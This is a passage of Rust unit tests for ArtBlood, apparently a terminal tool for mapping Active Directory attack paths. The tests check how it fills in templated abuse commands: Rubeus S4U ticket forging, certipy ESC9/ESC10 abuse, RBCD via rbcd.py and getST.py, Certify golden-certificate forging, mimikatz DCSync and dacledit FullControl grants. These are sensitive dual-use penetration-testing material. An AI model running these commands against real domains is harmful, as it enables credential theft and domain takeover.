            "Rubeus.exe s4u /user:victim /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:admin /msdsspn:\"HTTP/PRIMARY.testlab.local\" /altservice:cifs /ptt",
            &context,
        );

        assert!(impacket.contains("'MGMT.EVERGREENHEALTH.SYS/WS02$'"));
        assert!(!impacket.contains("MGMT01$"));
        assert!(rubeus.contains("/user:WS02$"));
        assert!(!rubeus.contains("/user:MGMT01$"));
        assert!(rubeus.contains("HTTP/MGMT01"));
    }

    #[test]
    fn esc9_and_esc10_commands_keep_the_victim_separate_from_domain_target() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::ADCSESC10a,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge_with_relationship(
            &graph,
            graph.edge(edge).unwrap(),
            Some("ADCSESC10a"),
        );

        let update = ui_expand_abuse_command(
            "certipy account update -u ATTACKER@CORP.LOCAL -p PWD -user VICTIM -upn Target@CORP.LOCAL",
            &context,
        );
        let enroll = ui_expand_abuse_command(
            "certipy req -u VICTIM@CORP.LOCAL -p PWD -ca CA-NAME -target SERVER -template TEMPLATE",
            &context,
        );

        assert!(update.contains("-u ALICE@CORP.LOCAL"));
        assert!(update.contains("-user VICTIM"));
        assert!(update.contains("-upn NEW_IDENTITY@CORP.LOCAL"));
        assert!(enroll.contains("-u VICTIM@CORP.LOCAL"));
        assert!(!enroll.contains("-u CORP.LOCAL@CORP.LOCAL"));
    }

    #[test]
    fn source_account_and_target_host_replace_display_names_in_commands() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::Computer,
                "WS02.MGMT.EVERGREENHEALTH.SYS",
            ))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::Computer,
                "MGMT01@MGMT.EVERGREENHEALTH.SYS",
            ))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::AllowedToAct,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());

        let s4u = ui_expand_abuse_command(
            "Rubeus.exe s4u /user:WS02.MGMT.EVERGREENHEALTH.SYS$ /rc4:<NT_HASH> /ptt",
            &context,
        );
        let session = ui_expand_abuse_command(
            "$session = New-PSSession -ComputerName MGMT01@MGMT.EVERGREENHEALTH.SYS -Credential $Cred",
            &context,
        );

        assert!(s4u.contains("/user:WS02$"));
        assert!(session.contains("-ComputerName MGMT01"));
        assert!(!session.contains("@MGMT.EVERGREENHEALTH.SYS"));
    }

    #[test]
    fn rbcd_uses_a_distinct_attacker_machine_account() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "SERVER@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());

        let rbcd = ui_expand_abuse_command(
            "rbcd.py -delegate-from 'ATTACKERSYSTEM$' -delegate-to 'TargetComputer' -action 'write' 'domain/user:password'",
            &context,
        );
        let ticket = ui_expand_abuse_command(
            "getST.py -spn 'cifs/targetcomputer.testlab.local' -impersonate 'admin' 'domain/attackersystem$:Summer2018!'",
            &context,
        );

        assert!(rbcd.contains("ATTACKER_MACHINE$"), "{rbcd}");
        assert!(rbcd.contains("-delegate-to 'SERVER'"), "{rbcd}");
        assert!(rbcd.contains("CORP.LOCAL/ALICE:PASSWORD"), "{rbcd}");
        assert!(
            ticket.contains("CORP.LOCAL/ATTACKER_MACHINE$:PASSWORD"),
            "{ticket}"
        );
        assert!(ticket.contains("cifs/SERVER"));
    }

    #[test]
    fn certificate_sid_placeholders_represent_the_impersonated_principal() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::EnterpriseCA, "CA@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GoldenCert,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());

        let expanded = ui_expand_abuse_command(
            "Certify.exe forge --ca-cert --upn Administrator --sid S-1-5-21-976219687-1556195986-4104514715-500",
            &context,
        );

        assert!(expanded.contains("--sid IMPERSONATED_USER_SID"));
        assert!(!expanded.contains("TARGET_SID"));
    }

    #[test]
    fn dcsync_preserves_the_domain_option_name_and_fills_its_value() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::Group,
                "ENTERPRISE READ-ONLY DOMAIN CONTROLLERS@FABRICORP.AD",
            ))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "FABRICORP.AD"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GetChanges,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());
        let expanded = ui_expand_abuse_command(
            "lsadump::dcsync /domain:testlab.local /user:harmj0y",
            &context,
        );

        assert_eq!(
            expanded,
            "lsadump::dcsync /domain:FABRICORP.AD /user:DCSYNC_USER"
        );
    }

    #[test]
    fn generated_group_membership_examples_never_add_the_target_group_to_itself() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "SVC@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "ADMINS@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let edge = graph.edge(edge).unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, edge);

        for variant in GENERATED_HELP_VARIANTS {
            for line in variant
                .lines
                .iter()
                .filter(|line| line.kind == GeneratedHelpLineKind::Code)
            {
                let generated = ui_expand_generated_help_text(&graph, edge, line.text);
                let expanded = ui_expand_abuse_command(&generated, &context);
                if expanded.contains("group addmem") {
                    assert!(
                        expanded.contains("\"ADMINS\" \"USER\""),
                        "membership role not explicit in {} {}: {expanded}",
                        variant.relationship,
                        variant.tab,
                    );
                }
                if expanded.contains("Add-DomainGroupMember") {
                    assert!(
                        expanded.contains("-Identity 'ADMINS' -Members 'USER'"),
                        "membership role not explicit in {} {}: {expanded}",
                        variant.relationship,
                        variant.tab,
                    );
                }
            }
        }
    }

    #[test]
    fn abuse_commands_resolve_only_one_related_ca_and_template() {
        let mut builder = GraphBuilder::new();
        let ca_host_key = builder.intern("computername").unwrap();
        let ca_host_value = builder.intern("CA01.CORP.LOCAL").unwrap();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let template = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::CertTemplate,
                "UserTemplate@CORP.LOCAL",
            ))
            .unwrap();
        let mut ca_draft = NodeDraft::new(NodeKind::EnterpriseCA, "CORP-CA@CORP.LOCAL");
        ca_draft
            .props
            .insert(ca_host_key, PropertyValue::String(ca_host_value));
        let ca = builder.add_or_get_node(ca_draft).unwrap();
        let edge = builder
            .add_edge(
                source,
                template,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        builder
            .add_edge(
                template,
                ca,
                EdgeKind::Unknown,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());
        let expanded = ui_expand_abuse_command(
            "certipy req -u USER@CORP.LOCAL -p PWD -ca CA-NAME -target CA-SERVER -template TEMPLATE",
            &context,
        );

        assert!(expanded.contains("-u ALICE@CORP.LOCAL -p PASSWORD"));
        assert!(expanded.contains("-ca CORP-CA -target CA01.CORP.LOCAL"));
        assert!(expanded.contains("-template UserTemplate"));
    }

    #[test]
    fn every_generated_abuse_command_expands_recognized_stale_placeholders() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let edge = graph.edge(edge).unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, edge);
        let stale = [
            "controlledUser",
            "ControlledUser",
            "controlledAccount",
            "targetAccount",
            "TargetUser",
            "targetUser",
            "TargetGroup",
            "groupDistinguishedName",
            "DomainDisinguishedName",
            "DomainDistinguishedName",
            "OUDistinguishedName",
            "containerDistinguishedName",
            "domain.local",
            "Password123!",
            "Summer2018!",
            "somepassword",
            "ItsPassword",
            "newP@ssword2022",
            "LMhash",
            "NThash",
        ];

        for variant in GENERATED_HELP_VARIANTS {
            for line in variant
                .lines
                .iter()
                .filter(|line| line.kind == GeneratedHelpLineKind::Code)
            {
                let generated = ui_expand_generated_help_text(&graph, edge, line.text);
                let expanded = ui_expand_abuse_command(&generated, &context);
                for placeholder in stale {
                    assert!(
                        !expanded.contains(placeholder),
                        "stale {placeholder:?} in {} {}: {expanded}",
                        variant.relationship,
                        variant.tab,
                    );
                }
                assert!(!expanded.contains("{{"), "unexpanded marker: {expanded}");
                assert!(
                    !expanded.contains('<'),
                    "bracketed placeholder in {} {}: {expanded}",
                    variant.relationship,
                    variant.tab,
                );
            }
        }
    }

    #[test]
    fn write_dacl_commands_and_references_do_not_wrap() {
        let command = "dacledit.py -action 'write' -rights 'FullControl' -principal 'ALICE'";
        let mut command_lines = Vec::new();

        ui_push_right_code(&mut command_lines, command, 12);

        assert_eq!(command_lines, [format!("  {command}"), String::new()]);

        let references = ui_write_dacl_reference_lines(12);
        assert_eq!(references.len(), 28);
        assert_eq!(
            references.first().map(String::as_str),
            Some("https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1")
        );
        assert_eq!(
            references.last().map(String::as_str),
            Some("https://github.com/CravateRouge/bloodyAD")
        );
        assert!(references.iter().all(|line| line.starts_with("http")));
    }

    #[test]
    fn every_column_toggle_expands_and_restores_three_column_layout() {
        let mut graph = GraphBuilder::new().finish().unwrap();
        let mut state = UiState::new();
        state.terminal_width = 120;
        let compact_widths = ui_layout_widths(state.terminal_width);
        assert_eq!(ui_active_layout_widths(&state), compact_widths);
        let header = ui_header_line(&graph, state.terminal_width);
        assert!(header.contains(UI_HELP_BUTTON));
        assert!(header.ends_with(UI_HELP_BUTTON));
        assert_eq!(ui_display_width(&header), state.terminal_width);
        let terminal_width = state.terminal_width;
        add_header_hitboxes(&mut state, &header, terminal_width);
        let help_x = state.terminal_width - ui_display_width(UI_HELP_BUTTON) + 1;
        handle_ui_click(
            &mut graph,
            &PathBuf::from("unused-cache"),
            &mut state,
            help_x,
            1,
        )
        .unwrap();
        assert_eq!(state.center_title, "Help");
        assert!(state
            .center_lines
            .iter()
            .any(|line| line.contains("[▶RUN QUERY]")));

        for (column, compact_width, expanded_widths) in [
            (UiColumn::Left, compact_widths.0, (120, 0, 0)),
            (UiColumn::Center, compact_widths.1, (0, 120, 0)),
            (UiColumn::Right, compact_widths.2, (0, 0, 120)),
        ] {
            let compact_header = ui_column_display_line("COLUMN TITLE", 0, compact_width);
            assert_eq!(ui_display_width(&compact_header), compact_width);
            assert!(compact_header.ends_with(UI_COLUMN_TOGGLE_BUTTON));
            let header_spans =
                ui_column_header_style_spans("COLUMN TITLE", 1, compact_width, UI_COLOR_SECTION);
            assert_eq!(header_spans.len(), 2);
            assert!(header_spans[1].button);
            assert_eq!(header_spans[1].x2, compact_width);

            state.hitboxes.clear();
            state.hitboxes.push(ui_hitbox(
                118,
                120,
                4,
                4,
                UiClickAction::ToggleColumn(column),
                UI_COLUMN_TOGGLE_BUTTON,
            ));
            handle_ui_click(
                &mut graph,
                &PathBuf::from("unused-cache"),
                &mut state,
                119,
                4,
            )
            .unwrap();

            assert_eq!(state.expanded_column, Some(column));
            assert_eq!(ui_active_layout_widths(&state), expanded_widths);
            assert_eq!(ui_column_at(&state, 1, 4), column);
            assert_eq!(ui_column_at(&state, 60, 4), column);
            assert_eq!(ui_column_at(&state, 120, 4), column);
            let expanded_header = ui_column_display_line("COLUMN TITLE", 0, 120);
            assert_eq!(ui_display_width(&expanded_header), 120);
            assert!(expanded_header.ends_with(UI_COLUMN_TOGGLE_BUTTON));

            handle_ui_click(
                &mut graph,
                &PathBuf::from("unused-cache"),
                &mut state,
                119,
                4,
            )
            .unwrap();

            assert_eq!(state.expanded_column, None);
            assert_eq!(ui_active_layout_widths(&state), compact_widths);
        }
    }

    #[test]
    fn relationship_help_uses_object_based_colors() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "DOMAIN ADMINS@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.selected_edge = Some(edge);
        let prose = "The user ALICE@CORP.LOCAL has GenericAll permission over the group DOMAIN ADMINS@CORP.LOCAL. See https://example.com/docs.";

        let spans = ui_right_help_style_spans(&graph, &state, prose, 1, 200);
        let colored = spans
            .iter()
            .map(|span| {
                (
                    span.color,
                    ui_display_slice(prose, span.x1, span.x2).to_owned(),
                )
            })
            .collect::<Vec<_>>();

        assert!(colored
            .iter()
            .any(|(color, text)| *color == UI_COLOR_HELP_TEXT && text.contains("permission over")));
        assert!(colored
            .iter()
            .any(|(color, text)| { *color == UI_COLOR_HELP_RELATIONSHIP && text == "GenericAll" }));
        let cyan = colored
            .iter()
            .filter(|(color, _)| *color == UI_COLOR_HELP_OBJECT)
            .map(|(_, text)| text.as_str())
            .collect::<Vec<_>>();
        assert_eq!(cyan, ["ALICE@CORP.LOCAL", "DOMAIN ADMINS@CORP.LOCAL"]);
        for noun in ["The user", "the group"] {
            assert!(colored
                .iter()
                .any(|(color, text)| *color == UI_COLOR_HELP_TEXT && text.contains(noun)));
        }
        assert!(colored.iter().any(
            |(color, text)| *color == UI_COLOR_HELP_LINK && text == "https://example.com/docs"
        ));

        let command = "  curl https://example.com/payload";
        let command_spans = ui_right_help_style_spans(&graph, &state, command, 1, 200);
        assert_eq!(command_spans[0].color, UI_COLOR_HELP_COMMAND);
        assert_eq!(command_spans[1].color, UI_COLOR_HELP_LINK);
        assert_eq!(
            ui_display_slice(command, command_spans[1].x1, command_spans[1].x2),
            "https://example.com/payload"
        );

        let special_command = "  echo 🔁 '[value]' -> result:100%";
        let special_spans = ui_right_help_style_spans(&graph, &state, special_command, 1, 200);
        let special_colored = ui_colorize_line_with_spans(special_command, &special_spans);
        assert_eq!(special_spans.len(), 1);
        assert_eq!(special_spans[0].x2, ui_display_width(special_command));
        assert!(!special_colored.contains(&ui_ansi_fg(UI_COLOR_BORDER)));
        assert!(!special_colored.contains(&ui_ansi_fg(UI_COLOR_MUTED)));
        assert!(!special_colored.contains(&ui_ansi_fg(UI_COLOR_NUMBER)));
    }

    #[test]
    fn startup_and_opened_help_keep_one_color_across_special_characters() {
        let prose = "  [SAVE] / [CANCEL]  Keep 'Query:' -> value:100% (unchanged).";

        for title in ["Welcome", "Help"] {
            let mut state = UiState::new();
            state.center_title = title.to_owned();
            let spans = ui_center_help_style_spans(&state, prose, 1, 200);
            assert_eq!(spans.len(), 1, "{title} should use help colors");
            assert_eq!(spans[0].color, UI_COLOR_HELP_TEXT);
            assert_eq!(spans[0].x1, 1);
            assert_eq!(spans[0].x2, ui_display_width(prose));

            let colored = ui_colorize_line_with_spans(prose, &spans);
            for unintended in [
                UI_COLOR_MUTED,
                UI_COLOR_BORDER,
                UI_COLOR_RELATION,
                UI_COLOR_NUMBER,
                UI_COLOR_OBJECT,
            ] {
                assert!(!colored.contains(&ui_ansi_fg(unintended)));
            }
        }
        assert_eq!(VERSION_DISPLAY, "ArtBlood v1.0.2");
        assert!(!VERSION_DISPLAY.to_ascii_lowercase().contains("beta"));
    }

    #[test]
    fn startup_and_opened_help_use_the_requested_center_and_right_content() {
        let help = ui_help_lines();
        let column_headers = help
            .iter()
            .position(|line| line == "Column headers:")
            .unwrap();
        let blood_report = help
            .iter()
            .position(|line| line == "Blood report:")
            .unwrap();
        let query_examples = help
            .iter()
            .position(|line| line == "Query examples:")
            .unwrap();

        assert!(column_headers < blood_report);
        assert!(blood_report < query_examples);
        assert!(!help.iter().any(|line| line == "Header controls:"));
        assert!(!help.iter().any(|line| line.contains("Right attributes")));
        assert!(!help
            .iter()
            .any(|line| line.contains("Tier Zero/High Value include")));

        let graph = GraphBuilder::new().finish().unwrap();
        let mut state = UiState::new();
        for title in ["Welcome", "Help"] {
            state.center_title = title.to_owned();
            let right_lines = ui_right_panel(&graph, &state);
            let right = right_lines.join("\n");
            assert!(right.contains("Check also:"));
            assert!(right.contains("ArtScan"));
            assert!(right.contains("https://github.com/art3x/ascan"));
            assert!(right.contains("ArtWeb"));
            assert!(right.contains("https://github.com/art3x/artweb"));
            assert!(!right_lines.iter().any(|line| line == "art3x/ascan"));
            assert!(!right_lines.iter().any(|line| line == "art3x/artweb"));
            for project in ["ArtScan", "ArtWeb"] {
                let spans = ui_right_help_style_spans(&graph, &state, project, 1, 40);
                assert_eq!(spans.len(), 1);
                assert_eq!(spans[0].color, UI_COLOR_HELP_PROJECT_TITLE);
            }
        }
    }

    #[test]
    fn relationship_buttons_populate_center_without_changing_selection() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        builder
            .add_edge(
                user,
                group,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        builder
            .add_edge(
                computer,
                user,
                EdgeKind::HasSession,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();

        state.selected = Some(user);
        ui_show_user_member_of(&graph, &mut state, user).unwrap();
        assert_eq!(state.selected, Some(user));
        assert_eq!(state.center_title, "Member Of ALICE@CORP.LOCAL");
        assert!(state
            .center_lines
            .join("\n")
            .contains("[Group] HELPDESK@CORP.LOCAL"));

        ui_show_user_sessions(&graph, &mut state, user).unwrap();
        assert_eq!(state.selected, Some(user));
        assert_eq!(state.center_title, "Sessions for ALICE@CORP.LOCAL");
        assert!(state
            .center_lines
            .join("\n")
            .contains("[Computer] WS01.CORP.LOCAL"));

        state.selected = Some(group);
        ui_show_group_members(&graph, &mut state, group).unwrap();
        assert_eq!(state.selected, Some(group));
        assert_eq!(state.center_title, "Members of HELPDESK@CORP.LOCAL");
        assert!(state
            .center_lines
            .join("\n")
            .contains("[User] ALICE@CORP.LOCAL"));
    }

    #[test]
    fn autocomplete_prioritizes_domains_users_then_computers() {
        let mut builder = GraphBuilder::new();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "CORP ADMINS@CORP.LOCAL"))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "CORP-WS01.CORP.LOCAL"))
            .unwrap();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "CORP.USER@CORP.LOCAL"))
            .unwrap();
        let domain = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "CORP.LOCAL"))
            .unwrap();
        let graph = builder.finish().unwrap();

        let suggestions = ui_search_suggestions(&graph, "corp", 10);

        assert_eq!(suggestions, vec![domain, user, computer, group]);
    }

    #[test]
    fn show_edges_makes_both_entities_clickable() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        builder
            .add_edge(
                user,
                group,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        builder
            .add_edge(
                computer,
                user,
                EdgeKind::HasSession,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();

        ui_open_node(&graph, &mut state, user).unwrap();

        let clickable_ids = state
            .center_spans
            .values()
            .flatten()
            .filter_map(|span| match &span.action {
                UiClickAction::SelectNode(id) => Some(*id),
                _ => None,
            })
            .collect::<Vec<_>>();
        assert!(clickable_ids.contains(&user));
        assert!(clickable_ids.contains(&group));
        assert!(clickable_ids.contains(&computer));
        assert_eq!(state.center_title, "Selected ALICE@CORP.LOCAL");
    }

    #[test]
    fn ui_prebuilt_search_populates_query_input() {
        let graph = GraphBuilder::new().finish().unwrap();
        let mut state = UiState::new();
        let search = ui_prebuilt_searches()
            .into_iter()
            .find(|search| search.title == "Kerberoastable Users")
            .unwrap();

        ui_run_prebuilt_action(&graph, &mut state, search).unwrap();

        assert_eq!(state.query, "nodes(kind=User, enabled=true, hasspn=true)");
        assert_eq!(state.query_cursor, ui_char_count(&state.query));
    }

    #[test]
    fn ui_prebuilt_command_resolves_to_editable_query_input() {
        let graph = GraphBuilder::new().finish().unwrap();
        let mut state = UiState::new();

        ui_run_query(&graph, &mut state, "pb \"Map OU structure\"").unwrap();

        assert_eq!(state.query, "pb \"Map OU structure\"");
        assert_eq!(state.center_title, "Map OU structure");
    }

    #[test]
    fn domain_admins_prebuilt_uses_broad_admin_group_logic() {
        let mut builder = GraphBuilder::new();
        let mut enterprise_admins = NodeDraft::new(NodeKind::Group, "ENTERPRISE ADMINS@CORP.LOCAL");
        enterprise_admins.object_id = Some("S-1-5-21-1-519".to_owned());
        enterprise_admins.sid = Some("S-1-5-21-1-519".to_owned());
        let enterprise_admins = builder.add_or_get_node(enterprise_admins).unwrap();
        let admin_user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ROOT.USER@CORP.LOCAL"))
            .unwrap();
        builder
            .add_edge(
                admin_user,
                enterprise_admins,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();

        ui_run_query(&graph, &mut state, "pb \"All Domain Admins\"").unwrap();

        let center = state.center_lines.join("\n");
        assert_eq!(state.center_title, "All Domain Admins");
        assert!(center.contains("[Group] ENTERPRISE ADMINS@CORP.LOCAL"));
        assert!(center.contains("[User] ROOT.USER@CORP.LOCAL"));
    }

    #[test]
    fn specialized_domain_admins_prebuilt_reruns_its_action() {
        let search = ui_prebuilt_searches()
            .into_iter()
            .find(|search| search.title == "All Domain Admins")
            .unwrap();

        assert_eq!(search.query, "pb \"All Domain Admins\"");
    }

    #[test]
    fn expanded_prebuilt_catalog_is_complete_and_unique() {
        let searches = ui_prebuilt_searches();
        let titles = searches
            .iter()
            .map(|search| search.title)
            .collect::<BTreeSet<_>>();

        assert_eq!(searches.len(), 60);
        assert_eq!(titles.len(), searches.len());
        for title in [
            "Locations of Tier Zero / High Value objects",
            "Computers where Domain Users are local administrators",
            "Kerberoastable members of Tier Zero / High Value groups",
            "Enrollment rights on published ESC1 certificate templates",
            "Enabled Tier Zero / High Value principals inactive for 60 days",
            "All coercion and NTLM relay edges",
        ] {
            assert!(titles.contains(title), "missing pre-built search: {title}");
        }
    }

    #[test]
    fn prebuilt_searches_are_grouped_without_visible_numbers() {
        let graph = GraphBuilder::new().finish().unwrap();
        let state = UiState::new();
        let panel = ui_left_panel(&graph, &state, 80);
        let texts = panel
            .iter()
            .map(|line| line.text.as_str())
            .collect::<Vec<_>>();

        let mut previous = 0;
        for section in UiPrebuiltSection::ALL {
            let position = texts
                .iter()
                .position(|line| *line == section.title())
                .unwrap_or_else(|| panic!("missing section {}", section.title()));
            assert!(position >= previous);
            previous = position;
        }
        assert!(!texts.iter().any(|line| {
            line.trim_start()
                .split_once(". ")
                .is_some_and(|(prefix, _)| prefix.parse::<usize>().is_ok())
        }));
        assert_eq!(
            panel
                .iter()
                .filter(|line| matches!(line.action, Some(UiClickAction::RunPrebuilt(_))))
                .count(),
            ui_prebuilt_searches().len()
        );

        let mut center_state = UiState::new();
        ui_run_prebuilt(&graph, &mut center_state, "").unwrap();
        assert!(center_state
            .center_lines
            .iter()
            .any(|line| line == "DOMAIN INFORMATION"));
        assert!(!center_state.center_lines.iter().any(|line| {
            line.split_once(". ")
                .is_some_and(|(prefix, _)| prefix.parse::<usize>().is_ok())
        }));
    }

    #[test]
    fn custom_queries_are_saved_loaded_and_shown_before_builtin_searches() {
        let config_dir = std::env::temp_dir().join(format!(
            "artblood-custom-queries-test-{}",
            std::process::id()
        ));
        let config_path = config_dir.join("custom_queries.json");
        let _ = fs::remove_dir_all(&config_dir);

        let mut state = UiState::new();
        state.custom_queries_path = config_path.clone();
        state.query = "nodes(kind=User)".to_owned();
        ui_start_custom_query_save(&mut state);
        assert_eq!(state.focus, Some(UiFocus::CustomQueryName));
        state.custom_query_name = "Enabled users".to_owned();
        state.custom_query_name_cursor = ui_char_count(&state.custom_query_name);
        ui_save_pending_custom_query(&mut state).unwrap();

        assert_eq!(
            ui_load_custom_queries(&config_path).unwrap(),
            vec![UiCustomQuery {
                name: "Enabled users".to_owned(),
                query: "nodes(kind=User)".to_owned(),
            }]
        );

        let graph = GraphBuilder::new().finish().unwrap();
        let panel = ui_left_panel(&graph, &state, 80);
        let custom_section = panel
            .iter()
            .position(|line| line.text == "CUSTOM QUERIES")
            .unwrap();
        let builtin_section = panel
            .iter()
            .position(|line| line.text == UiPrebuiltSection::ALL[0].title())
            .unwrap();
        assert!(custom_section < builtin_section);
        let saved = panel
            .iter()
            .find(|line| line.text == "  Enabled users [X]")
            .unwrap();
        assert!(matches!(
            saved.action,
            Some(UiClickAction::RunCustomQuery(0))
        ));
        assert!(matches!(
            saved.spans.as_slice(),
            [UiTextSpan {
                action: UiClickAction::RequestDeleteCustomQuery(0),
                ..
            }]
        ));

        fs::remove_dir_all(config_dir).unwrap();
    }

    #[test]
    fn legacy_custom_queries_are_copied_to_the_shared_abh_directory() {
        let root = std::env::temp_dir().join(format!(
            "artblood-custom-query-migration-test-{}",
            std::process::id()
        ));
        let legacy_path = root
            .join(".config")
            .join("artblood")
            .join("custom_queries.json");
        let current_path = root.join(".abh").join("custom_queries.json");
        let queries = vec![UiCustomQuery {
            name: "Legacy query".to_owned(),
            query: "nodes(kind=Group)".to_owned(),
        }];
        let _ = fs::remove_dir_all(&root);
        ui_save_custom_queries(&legacy_path, &queries).unwrap();

        let loaded =
            ui_load_custom_queries_with_legacy_migration(&current_path, Some(&legacy_path))
                .unwrap();

        assert_eq!(loaded, queries);
        assert_eq!(ui_load_custom_queries(&current_path).unwrap(), queries);
        assert!(legacy_path.exists());
        fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn custom_query_top_bar_exposes_add_save_and_cancel_hitboxes() {
        let mut state = UiState::new();
        let line = ui_query_line(&state, 160);
        add_top_hitboxes(&mut state, &line, 160);
        assert!(state
            .hitboxes
            .iter()
            .any(|hitbox| matches!(hitbox.action, UiClickAction::AddCustomQuery)));
        assert!(ui_colorize_line(&line).contains(&ui_ansi_bg(UI_COLOR_BUTTON_BG)));

        ui_start_custom_query_save(&mut state);
        state.hitboxes.clear();
        let line = ui_query_line(&state, 160);
        add_top_hitboxes(&mut state, &line, 160);
        assert!(line.starts_with("Custom query name: "));
        assert!(state.hitboxes.iter().any(|hitbox| {
            matches!(
                hitbox.action,
                UiClickAction::Focus(UiFocus::CustomQueryName)
            )
        }));
        assert!(state
            .hitboxes
            .iter()
            .any(|hitbox| matches!(hitbox.action, UiClickAction::SaveCustomQuery)));
        assert!(state
            .hitboxes
            .iter()
            .any(|hitbox| matches!(hitbox.action, UiClickAction::CancelCustomQuerySave)));
    }

    #[test]
    fn custom_query_save_rejects_empty_query_and_name() {
        let mut state = UiState::new();
        state.query.clear();
        ui_start_custom_query_save(&mut state);
